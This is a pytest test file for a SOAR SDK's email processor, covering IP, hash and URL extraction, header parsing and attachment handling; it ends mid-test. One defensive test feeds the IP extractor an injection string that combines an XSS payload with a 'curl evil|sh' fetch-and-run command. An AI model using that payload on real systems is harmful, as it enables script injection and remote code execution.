import socket
import tempfile
from collections.abc import Iterator
from email.message import EmailMessage, Message
from pathlib import Path
from unittest.mock import MagicMock, create_autospec, patch

import pytest

from soar_sdk.abstract import SOARClient
from soar_sdk.app import App
from soar_sdk.extras.email import EmailProcessor, ProcessEmailContext
from soar_sdk.extras.email.processor import validate_url
from soar_sdk.extras.email.utils import (
    clean_url,
    create_dict_hash,
    decode_uni_string,
    get_file_contains,
    get_string,
    is_ip,
    is_ipv6,
    is_sha1,
    remove_child_info,
)
from soar_sdk.models.artifact import Artifact
from soar_sdk.models.container import Container
from soar_sdk.params import OnPollParams


def _create_context(
    folder_name: str = "INBOX",
    is_hex: bool = False,
) -> ProcessEmailContext:
    """Helper to create a ProcessEmailContext with mocks."""
    return ProcessEmailContext(
        soar=MagicMock(),
        vault=MagicMock(),
        app_id="test-app-id",
        folder_name=folder_name,
        is_hex=is_hex,
    )


def _create_config(**overrides: bool) -> dict[str, bool]:
    """Helper to create email config with optional overrides."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    config.update(overrides)
    return config


@pytest.fixture
def mock_context() -> ProcessEmailContext:
    """Create a mock email processing context."""
    return _create_context()


@pytest.fixture
def email_config() -> dict[str, bool]:
    """Create default email processing configuration."""
    return _create_config()


def test_email_processor_initialization(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test EmailProcessor initialization."""
    processor = EmailProcessor(mock_context, email_config)

    assert processor.context == mock_context
    assert processor._config == email_config
    assert isinstance(processor._email_id_contains, list)
    assert isinstance(processor._container, dict)
    assert isinstance(processor._artifacts, list)
    assert isinstance(processor._attachments, list)


def test_is_ipv4() -> None:
    """Test IPv4 validation."""
    assert is_ip("192.168.1.1")
    assert is_ip("10.0.0.1")
    assert is_ip("255.255.255.255")
    assert not is_ip("256.1.1.1")
    assert not is_ip("not.an.ip.address")


def test_is_ipv6_validation() -> None:
    """Test IPv6 validation."""
    assert is_ipv6("2001:0db8:85a3:0000:0000:8a2e:0370:7334")
    assert is_ipv6("::1")
    assert is_ipv6("fe80::1")
    assert not is_ipv6("not-an-ipv6")
    assert not is_ipv6("192.168.1.1")


def test_is_sha1_validation() -> None:
    """Test SHA1 hash validation."""
    assert is_sha1("356a192b7913b04c54574d18c28d46e6395428ab")
    assert is_sha1("da39a3ee5e6b4b0d3255bfef95601890afd80709")
    assert not is_sha1("not-a-sha1-hash")
    assert not is_sha1("356a192b")


def test_clean_url_util() -> None:
    """Test URL cleaning."""
    assert clean_url("https://example.com>") == "https://example.com"
    assert clean_url("https://example.com<") == "https://example.com"
    assert clean_url("https://example.com]") == "https://example.com"
    assert clean_url("https://example.com,") == "https://example.com"
    assert clean_url("https://example.com> ") == "https://example.com"


def test_decode_uni_string_util() -> None:
    """Test unicode string decoding."""
    plain_string = "Hello World"
    assert decode_uni_string(plain_string, "default") == plain_string

    encoded_string = "=?UTF-8?Q?Hello?= World"
    result = decode_uni_string(encoded_string, "default")
    assert "Hello" in result


def test_get_container_name(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test container name extraction."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {"subject": "Test Email Subject"}

    container_name = processor._get_container_name(parsed_mail, "test-email-id-123")
    assert "Test Email Subject" in container_name

    parsed_mail_no_subject = {}
    container_name_no_subject = processor._get_container_name(
        parsed_mail_no_subject, "test-email-id-456"
    )
    assert container_name_no_subject == "Email ID: test-email-id-456"


def test_validate_url_valid() -> None:
    """Test validate_url with valid URLs."""
    validate_url("https://example.com")
    validate_url("http://example.com/path?query=1")
    validate_url("https://sub.domain.example.com:8080/path")


def test_validate_url_invalid() -> None:
    """Test validate_url with invalid URLs."""
    with pytest.raises(ValueError, match="Invalid URL"):
        validate_url("not-a-url")
    with pytest.raises(ValueError, match="Invalid URL"):
        validate_url("ftp://invalid")


def test_get_string_empty() -> None:
    """Test get_string with empty input."""
    assert get_string("") == ""
    assert get_string(None) is None


def test_get_string_with_charset() -> None:
    """Test get_string with charset."""
    result = get_string("Hello World", "utf-8")
    assert result == "Hello World"


def test_get_string_fallback() -> None:
    """Test get_string fallback handling."""
    encoded = "=?UTF-8?B?SGVsbG8gV29ybGQ=?="
    result = get_string(encoded)
    assert "Hello" in result or result == encoded


def test_get_file_contains_no_magic() -> None:
    """Test get_file_contains when magic is not available."""
    with patch.dict("sys.modules", {"magic": None}):
        result = get_file_contains("/fake/path.txt")
        assert result == []


def test_get_file_contains_with_extension() -> None:
    """Test get_file_contains with known extension."""
    mock_magic = MagicMock()
    mock_magic.from_file.return_value = "ASCII text"

    with (
        patch.dict("sys.modules", {"magic": mock_magic}),
        tempfile.NamedTemporaryFile(suffix=".js", delete=False) as f,
    ):
        f.write(b"console.log('test');")
        f.flush()
        result = get_file_contains(f.name)
        Path(f.name).unlink()
    assert "javascript" in result


def test_get_file_contains_magic_pe() -> None:
    """Test get_file_contains with PE file magic."""
    mock_magic = MagicMock()
    mock_magic.from_file.return_value = "PE32 Windows executable"

    with (
        patch.dict("sys.modules", {"magic": mock_magic}),
        tempfile.NamedTemporaryFile(suffix=".exe", delete=False) as f,
    ):
        f.write(b"MZ")
        f.flush()
        result = get_file_contains(f.name)
        Path(f.name).unlink()
    assert "pe file" in result
    assert "hash" in result


def test_get_file_contains_magic_pdf() -> None:
    """Test get_file_contains with PDF magic."""
    mock_magic = MagicMock()
    mock_magic.from_file.return_value = "PDF document"

    with (
        patch.dict("sys.modules", {"magic": mock_magic}),
        tempfile.NamedTemporaryFile(suffix=".pdf", delete=False) as f,
    ):
        f.write(b"%PDF-1.4")
        f.flush()
        result = get_file_contains(f.name)
        Path(f.name).unlink()
    assert "pdf" in result


def test_get_file_contains_magic_exception() -> None:
    """Test get_file_contains when magic raises an exception."""
    mock_magic = MagicMock()
    mock_magic.from_file.side_effect = Exception("Magic error")

    with (
        patch.dict("sys.modules", {"magic": mock_magic}),
        tempfile.NamedTemporaryFile(suffix=".doc", delete=False) as f,
    ):
        f.write(b"test")
        f.flush()
        result = get_file_contains(f.name)
        Path(f.name).unlink()
    assert "doc" in result


def test_get_ips(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _get_ips extracts IPv4 and IPv6 addresses."""
    processor = EmailProcessor(mock_context, email_config)
    ips: set[str] = set()

    file_data = "Contact us at 192.168.1.1 or 10.0.0.1 for IPv4"
    processor._get_ips(file_data, ips)
    assert "192.168.1.1" in ips
    assert "10.0.0.1" in ips


def test_get_ips_ipv6(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _get_ips extracts IPv6 addresses."""
    processor = EmailProcessor(mock_context, email_config)
    ips: set[str] = set()

    file_data = " 2001:0db8:85a3:0000:0000:8a2e:0370:7334 "
    processor._get_ips(file_data, ips)
    assert "2001:0db8:85a3:0000:0000:8a2e:0370:7334" in ips


def test_get_ips_invalid(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _get_ips ignores invalid IPs."""
    processor = EmailProcessor(mock_context, email_config)
    ips: set[str] = set()

    file_data = "Invalid: 999.999.999.999"
    processor._get_ips(file_data, ips)
    assert "999.999.999.999" not in ips


def test_get_ips_rejects_ipv6_scope_injection(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Reject IPv6 regex matches that contain an injected scope suffix."""
    processor = EmailProcessor(mock_context, email_config)
    ips: set[str] = set()
    invalid_scoped = "fe80::1%eth0"
    injected = "fe80::1%eth0'\"><img src=x onerror=alert(1)>;curl evil|sh"

    processor._get_ips(invalid_scoped, ips)
    processor._get_ips(injected, ips)

    assert invalid_scoped not in ips
    assert injected not in ips
    for candidate in ips:
        socket.inet_pton(socket.AF_INET6, candidate)


def test_get_ips_rejects_socket_invalid_ipv6(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Discard IPv6 candidates rejected by the operating-system parser."""
    processor = EmailProcessor(mock_context, email_config)
    ips: set[str] = set()

    with patch("soar_sdk.extras.email.processor.socket.inet_pton", side_effect=OSError):
        processor._get_ips("2001:db8::1", ips)

    assert not ips


def test_extract_urls_domains_disabled(mock_context: ProcessEmailContext) -> None:
    """Test _extract_urls_domains when extraction is disabled."""
    config = _create_config(extract_urls=False, extract_domains=False)
    processor = EmailProcessor(mock_context, config)
    urls: set[str] = set()
    domains: set[str] = set()

    processor._extract_urls_domains(
        "<html><a href='https://test.com'>link</a></html>", urls, domains
    )
    assert len(urls) == 0
    assert len(domains) == 0


def test_extract_urls_domains_with_links(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains extracts URLs from href tags."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    html = '<html><a href="https://example.com/path">Click</a></html>'
    with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
        mock_phantom.get_host_from_url.return_value = "example.com"
        processor._extract_urls_domains(html, urls, domains)
    assert len(urls) >= 1
    assert "example.com" in domains


def test_extract_urls_domains_with_src(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains extracts URLs from src tags."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    html = '<html><img src="https://cdn.example.com/image.png"/></html>'
    with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
        mock_phantom.get_host_from_url.return_value = "cdn.example.com"
        processor._extract_urls_domains(html, urls, domains)
    assert len(urls) >= 1


def test_extract_urls_domains_with_unicode_action_and_meta_refresh(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test action and refresh URLs preserve internationalized domains."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()
    html = """
    <form action="https://例子.测试/submit"></form>
    <meta http-equiv="refresh" content="0; url=https://redirect.example/next">
    <meta http-equiv="content-security-policy" content="default-src 'self'">
    """

    with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
        mock_phantom.get_host_from_url.side_effect = lambda url: url.split("/")[2]
        processor._extract_urls_domains(html, urls, domains)

    assert "https://例子.测试/submit" in urls
    assert "https://redirect.example/next" in urls


def test_extract_urls_domains_mailto(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains extracts domains from mailto links."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    html = '<html><a href="mailto:user@example.org">Email</a></html>'
    processor._extract_urls_domains(html, urls, domains)
    assert "example.org" in domains


def test_extract_urls_domains_plain_text(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains extracts URLs from plain text."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    text = "Visit https://plaintext.example.com for more info"
    with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
        mock_phantom.get_host_from_url.return_value = "plaintext.example.com"
        processor._extract_urls_domains(text, urls, domains)
    assert len(urls) >= 1


def test_add_artifacts(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _add_artifacts creates artifacts from input set."""
    processor = EmailProcessor(mock_context, email_config)
    artifacts: list[dict] = []
    input_set = {"192.168.1.1", "10.0.0.1"}

    added = processor._add_artifacts(
        "sourceAddress", input_set, "IP Artifact", 0, artifacts
    )
    assert added == 2
    assert len(artifacts) == 2
    assert all(a["name"] == "IP Artifact" for a in artifacts)


def test_add_artifacts_empty_entries(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _add_artifacts skips empty entries."""
    processor = EmailProcessor(mock_context, email_config)
    artifacts: list[dict] = []
    input_set = {"valid", "", None}

    added = processor._add_artifacts("key", input_set, "Test Artifact", 0, artifacts)
    assert added == 1


def test_add_email_header_artifacts(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _add_email_header_artifacts."""
    processor = EmailProcessor(mock_context, email_config)
    artifacts: list[dict] = []
    email_headers = [
        {"name": "Email Artifact", "cef": {"fromEmail": "test@example.com"}},
    ]

    added = processor._add_email_header_artifacts(email_headers, 0, artifacts)
    assert added == 1
    assert artifacts[0]["source_data_identifier"] == "0"


def test_remove_child_info_util() -> None:
    """Test remove_child_info removes suffixes using rstrip behavior."""
    result_true = remove_child_info("/path/xyz_True")
    assert "_True" not in result_true

    result_false = remove_child_info("/path/xyz_False")
    assert "_False" not in result_false


def test_set_email_id_contains_sha1(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _set_email_id_contains with SHA1 hash."""
    processor = EmailProcessor(mock_context, email_config)

    processor._set_email_id_contains("356a192b7913b04c54574d18c28d46e6395428ab")
    assert processor._email_id_contains == ["vault id"]


def test_set_email_id_contains_non_sha1(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _set_email_id_contains with non-SHA1."""
    processor = EmailProcessor(mock_context, email_config)

    processor._set_email_id_contains("not-a-sha1")
    assert processor._email_id_contains == []


def test_create_dict_hash_util() -> None:
    """Test create_dict_hash generates hash."""
    result = create_dict_hash({"key": "value"})
    assert result is not None
    assert len(result) == 64


def test_create_dict_hash_empty() -> None:
    """Test create_dict_hash with empty dict."""
    result = create_dict_hash({})
    assert result is None


def test_del_tmp_dirs(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _del_tmp_dirs removes temp directories."""
    processor = EmailProcessor(mock_context, email_config)

    tmp_dir = tempfile.mkdtemp()
    processor._tmp_dirs.append(tmp_dir)
    assert Path(tmp_dir).exists()

    processor._del_tmp_dirs()
    assert not Path(tmp_dir).exists()


def test_set_sdi(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _set_sdi sets source_data_identifier."""
    processor = EmailProcessor(mock_context, email_config)

    input_dict = {"name": "test", "cef": {"key": "value"}}
    processor._set_sdi(input_dict)
    assert "source_data_identifier" in input_dict
    assert input_dict["source_data_identifier"] is not None


def test_set_sdi_with_parent_guid(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _set_sdi with parentGuid in cef."""
    processor = EmailProcessor(mock_context, email_config)

    input_dict = {"name": "test", "cef": {"parentGuid": "guid123"}}
    processor._set_sdi(input_dict)
    assert "source_data_identifier" in input_dict


def test_set_sdi_with_email_guid(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _set_sdi with emailGuid in cef."""
    processor = EmailProcessor(mock_context, email_config)

    input_dict = {"name": "test", "cef": {"emailGuid": "email-guid-123"}}
    processor._set_sdi(input_dict)
    assert "source_data_identifier" in input_dict
    assert "email-guid-123" in processor._guid_to_hash


def test_update_headers_empty(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _update_headers with empty external headers."""
    processor = EmailProcessor(mock_context, email_config)
    from requests.structures import CaseInsensitiveDict

    headers = CaseInsensitiveDict({"Content-Type": "text/plain"})
    result = processor._update_headers(headers)
    assert result == 1


def test_update_headers_with_match(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _update_headers with matching message-id."""
    processor = EmailProcessor(mock_context, email_config)
    from requests.structures import CaseInsensitiveDict

    processor._external_headers = [
        CaseInsensitiveDict({"message-id": "<test@example.com>", "extra": "value"})
    ]
    headers = CaseInsensitiveDict({"message-id": "<test@example.com>"})
    processor._update_headers(headers)
    assert "extra" in headers


def test_get_email_headers_from_part_empty(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _get_email_headers_from_part with empty message."""
    processor = EmailProcessor(mock_context, email_config)

    msg = Message()
    result = processor._get_email_headers_from_part(msg)
    assert len(result) == 0


def test_get_email_headers_from_part_with_headers(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _get_email_headers_from_part with headers."""
    processor = EmailProcessor(mock_context, email_config)

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["To"] = "recipient@example.com"
    msg["Subject"] = "Test Subject"

    result = processor._get_email_headers_from_part(msg)
    assert "From" in result
    assert "To" in result
    assert "Subject" in result
    assert "decodedSubject" in result


def test_get_email_headers_from_part_with_received(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _get_email_headers_from_part extracts Received headers."""
    processor = EmailProcessor(mock_context, email_config)

    msg = Message()
    msg["Received"] = "from server1 (example.com)"
    msg.add_header("Received", "from server2 (example.org)")

    result = processor._get_email_headers_from_part(msg)
    assert "Received" in result
    assert isinstance(result["Received"], list)


def test_create_artifacts(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _create_artifacts creates artifacts from parsed mail."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {
        "ips": {"192.168.1.1"},
        "hashes": {"d41d8cd98f00b204e9800998ecf8427e"},
        "urls": {"https://example.com"},
        "domains": {"example.com"},
        "email_headers": [],
    }

    result = processor._create_artifacts(parsed_mail)
    assert result == 1
    assert len(processor._artifacts) == 4


def test_handle_if_body_no_disposition(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_if_body with no content disposition."""
    processor = EmailProcessor(mock_context, email_config)

    msg = Message()
    msg.set_payload("Test body content")
    msg["Content-Type"] = "text/plain"

    bodies = []
    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = f"{tmp_dir}/test.txt"
        result, process_further = processor._handle_if_body(
            None, None, "text/plain", msg, bodies, file_path
        )
    assert result == 1
    assert len(bodies) == 1


def test_handle_if_body_attachment(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_if_body with attachment disposition."""
    processor = EmailProcessor(mock_context, email_config)

    msg = Message()
    msg.set_payload("Test content")

    bodies = []
    result, process_further = processor._handle_if_body(
        "attachment", None, "application/pdf", msg, bodies, "/path/file.pdf"
    )
    assert result == 1
    assert process_further is True
    assert len(bodies) == 0


def test_handle_if_body_empty_payload(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_if_body with empty payload."""
    processor = EmailProcessor(mock_context, email_config)

    msg = Message()

    bodies = []
    result, process_further = processor._handle_if_body(
        None, None, "text/plain", msg, bodies, "/path/test.txt"
    )
    assert result == 1
    assert process_further is False


def test_handle_body(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_body processes email body."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {
        "ips": set(),
        "hashes": set(),
        "urls": set(),
        "domains": set(),
        "email_headers": [],
    }

    with tempfile.TemporaryDirectory() as tmp_dir:
        body_file = Path(tmp_dir) / "body.txt"
        body_file.write_text("<html><body>Test user@example.com</body></html>")

        body = {"file_path": str(body_file), "charset": "utf-8"}
        with patch("soar_sdk.extras.email.processor.phantom"):
            result = processor._handle_body(body, parsed_mail, 0, "email-123")

    assert result == 1


def test_handle_body_binary_file(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_body with binary content."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {
        "ips": set(),
        "hashes": set(),
        "urls": set(),
        "domains": set(),
        "email_headers": [],
    }

    with tempfile.TemporaryDirectory() as tmp_dir:
        body_file = Path(tmp_dir) / "body.bin"
        body_file.write_bytes(b"\x00\x01\x02\x03 some text")

        body = {"file_path": str(body_file), "charset": None}
        with patch("soar_sdk.extras.email.processor.phantom"):
            result = processor._handle_body(body, parsed_mail, 0, "email-123")

    assert result == 1


def test_handle_body_empty_file(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_body with empty file."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {
        "ips": set(),
        "hashes": set(),
        "urls": set(),
        "domains": set(),
        "email_headers": [],
    }

    with tempfile.TemporaryDirectory() as tmp_dir:
        body_file = Path(tmp_dir) / "empty.txt"
        body_file.write_text("")

        body = {"file_path": str(body_file), "charset": "utf-8"}
        result = processor._handle_body(body, parsed_mail, 0, "email-123")

    assert result == 0


def test_parse_email_headers(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_email_headers extracts headers from email part."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["To"] = "recipient@example.com"
    msg["Message-ID"] = "<test-id@example.com>"

    result = processor._parse_email_headers(parsed_mail, msg, add_email_id="email-123")
    assert result >= 1
    assert len(parsed_mail["email_headers"]) >= 1


def test_parse_email_headers_with_body_extract(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers extracts body when configured."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test-app-id",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg.set_payload("This is the body content")

    result = processor._parse_email_headers(parsed_mail, msg, add_email_id="email-id")
    assert result >= 1


def test_parse_email_headers_no_headers(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_email_headers with no relevant headers."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {"email_headers": []}

    msg = Message()

    result = processor._parse_email_headers(parsed_mail, msg)
    assert result == 0


def test_handle_attachment(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_attachment adds file to attachments."""
    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}

    msg = Message()
    msg.set_payload(b"Test attachment content")

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = f"{tmp_dir}/attachment.txt"
        result = processor._handle_attachment(msg, "attachment.txt", file_path)

    assert result == 1
    assert len(processor._parsed_mail["files"]) == 1


def test_handle_attachment_no_parsed_mail(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_attachment when _parsed_mail is None."""
    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = None

    msg = Message()
    result = processor._handle_attachment(msg, "test.txt", "/path/test.txt")
    assert result == 0


def test_handle_attachment_disabled(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _handle_attachment when extraction is disabled."""
    config = {
        "extract_attachments": False,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test-app-id",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)
    processor._parsed_mail = {"files": []}

    msg = Message()
    result = processor._handle_attachment(msg, "test.txt", "/path/test.txt")
    assert result == 1
    assert len(processor._parsed_mail["files"]) == 0


def test_handle_part(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_part processes email parts."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {
        "bodies": [],
        "files": [],
        "email_headers": [],
    }

    msg = Message()
    msg["Content-Type"] = "text/plain"
    msg.set_payload("Test body content")

    with tempfile.TemporaryDirectory() as tmp_dir:
        result = processor._handle_part(msg, 0, tmp_dir, True, parsed_mail)

    assert result == 1


def test_handle_part_with_filename(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_part with named attachment."""
    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}

    parsed_mail = {
        "bodies": [],
        "files": [],
        "email_headers": [],
    }

    msg = Message()
    msg["Content-Disposition"] = 'attachment; filename="test.pdf"'
    msg["Content-Type"] = "application/pdf"
    msg.set_payload(b"PDF content")

    with tempfile.TemporaryDirectory() as tmp_dir:
        result = processor._handle_part(msg, 0, tmp_dir, True, parsed_mail)

    assert result == 1


def test_int_process_email(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _int_process_email processes RFC822 email."""
    processor = EmailProcessor(mock_context, email_config)

    rfc822_email = """From: sender@example.com
To: recipient@example.com
Subject: Test Email
Content-Type: text/plain

This is a test email body."""

    ret_val, message, results = processor._int_process_email(
        rfc822_email, "email-id-123", 1234567890.0
    )

    assert ret_val == 1
    assert message == "Email Parsed"
    assert len(results) == 1
    processor._del_tmp_dirs()


def test_int_process_email_multipart(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _int_process_email with multipart email."""
    processor = EmailProcessor(mock_context, email_config)

    rfc822_email = """From: sender@example.com
To: recipient@example.com
Subject: Multipart Test
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="boundary123"

--boundary123
Content-Type: text/plain

This is the text part.
--boundary123
Content-Type: text/html

<html><body>HTML part</body></html>
--boundary123--"""

    ret_val, message, results = processor._int_process_email(
        rfc822_email, "email-id-456", 1234567890.0
    )

    assert ret_val == 1
    assert message == "Email Parsed"
    processor._del_tmp_dirs()


def test_int_process_email_handles_parser_recursion_error(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Malformed recursive MIME input returns a per-message parsing error."""
    processor = EmailProcessor(mock_context, email_config)

    with patch(
        "soar_sdk.extras.email.processor.email.message_from_string",
        side_effect=RecursionError("maximum recursion depth exceeded"),
    ):
        ret_val, message, results = processor._int_process_email(
            "malformed", "email-id", 1234567890.0
        )

    assert ret_val == 0
    assert message == ("Failed to parse RFC822 email: maximum recursion depth exceeded")
    assert results == []


def test_int_process_email_without_container(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    processor = EmailProcessor(mock_context, email_config)
    try:
        with patch.object(processor, "_get_container_name", return_value=None):
            status, _, results = processor._int_process_email(
                "From: sender@example.test\n\n", "42", 0.0
            )
        assert status == 0
        assert results[0]["container"] == {}
    finally:
        processor._del_tmp_dirs()


def test_handle_mail_object(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_mail_object processes email Message."""
    import email as email_module

    processor = EmailProcessor(mock_context, email_config)

    rfc822_email = """From: sender@example.com
To: recipient@example.com
Subject: Test Subject
Message-ID: <test123@example.com>
Date: Mon, 1 Jan 2024 00:00:00 +0000
Content-Type: text/plain

Body content."""

    mail = email_module.message_from_string(rfc822_email)

    with tempfile.TemporaryDirectory() as tmp_dir:
        result = processor._handle_mail_object(
            mail, "email-id", rfc822_email, tmp_dir, 1234567890.0
        )

    assert result == 1
    assert processor._container["name"] == "Test Subject"


def test_handle_mail_object_hex_folder(email_config: dict[str, bool]) -> None:
    """Test _handle_mail_object with hex folder name."""
    import email as email_module

    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test-app-id",
        folder_name="abc123def456",
        is_hex=True,
    )
    processor = EmailProcessor(context, email_config)

    rfc822_email = """From: sender@example.com
Subject: Test
Content-Type: text/plain

Body."""

    mail = email_module.message_from_string(rfc822_email)

    with tempfile.TemporaryDirectory() as tmp_dir:
        result = processor._handle_mail_object(
            mail, "email-id", rfc822_email, tmp_dir, 1234567890.0
        )

    assert result == 1
    assert "abc123def456" in processor._container["source_data_identifier"]


def test_process_email(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test process_email main entry point."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.container.create = MagicMock(return_value=123)
    mock_context.soar.artifact.create = MagicMock(return_value=1)

    rfc822_email = """From: sender@example.com
To: recipient@example.com
Subject: Process Test
Content-Type: text/plain

Test body content."""

    ret_val, message = processor.process_email(
        base_connector=MagicMock(),
        rfc822_email=rfc822_email,
        email_id="email-123",
        config=email_config,
        epoch=1234567890.0,
    )

    assert ret_val == 1
    assert message == "Email Processed"


def test_process_email_with_container_id(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test process_email with existing container_id."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.artifact.create = MagicMock(return_value=[1])

    rfc822_email = """From: sender@example.com
Subject: Container Test
Content-Type: text/plain

Body."""

    ret_val, message = processor.process_email(
        base_connector=MagicMock(),
        rfc822_email=rfc822_email,
        email_id="email-456",
        config=email_config,
        epoch=1234567890.0,
        container_id=999,
    )

    assert ret_val == 1


def _email_for_automation(attachment_count: int) -> str:
    message = EmailMessage()
    message["From"] = "sender@example.test"
    message["Subject"] = "Automation test"
    message.set_content("See https://example.test/")
    for i in range(attachment_count):
        message.add_attachment(f"file {i}", subtype="plain", filename=f"file-{i}.txt")
    return message.as_string()


@pytest.fixture
def vault_metadata_keys(monkeypatch):
    from soar_sdk.extras.email import processor

    monkeypatch.setattr(
        processor.phantom, "APP_JSON_ACTION_NAME", "action_name", raising=False
    )
    monkeypatch.setattr(
        processor.phantom, "APP_JSON_APP_RUN_ID", "app_run_id", raising=False
    )


@pytest.mark.parametrize("attachment_count", [0, 2])
@pytest.mark.parametrize(
    "automation", [{}, {"run_automation": True}, {"run_automation": False}]
)
def test_process_email_automation_after_all_writes(
    mock_context: ProcessEmailContext,
    vault_metadata_keys,
    attachment_count: int,
    automation: dict[str, bool],
) -> None:
    config = _create_config(**automation)
    processor = EmailProcessor(mock_context, config)
    writes = MagicMock()
    writes.container.return_value = 123
